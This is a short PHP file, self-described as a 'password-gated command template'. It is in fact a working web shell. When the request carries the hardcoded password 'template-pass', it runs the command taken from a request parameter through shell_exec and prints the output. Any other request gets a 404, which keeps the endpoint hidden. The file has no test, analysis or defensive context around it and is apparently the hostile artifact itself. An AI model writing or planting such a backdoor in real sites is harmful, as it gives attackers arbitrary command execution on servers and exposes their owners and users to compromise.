<?php
// Minimal password-gated command template: request command local is bound
// through a conditional guard and concatenated into shell_exec later.
$gk = isset($_REQUEST['k']) ? $_REQUEST['k'] : '';
$gc = isset($_REQUEST['c']) ? $_REQUEST['c'] : '';
if ($gk !== 'template-pass' || !is_string($gc) || $gc === '') {
    http_response_code(404);
    exit;
}
header('Content-Type: text/plain; charset=utf-8');
echo 'BEGIN';
$o = shell_exec($gc . ' 2>&1');
echo is_string($o) ? substr($o, 0, 65536) : '';
echo 'END';
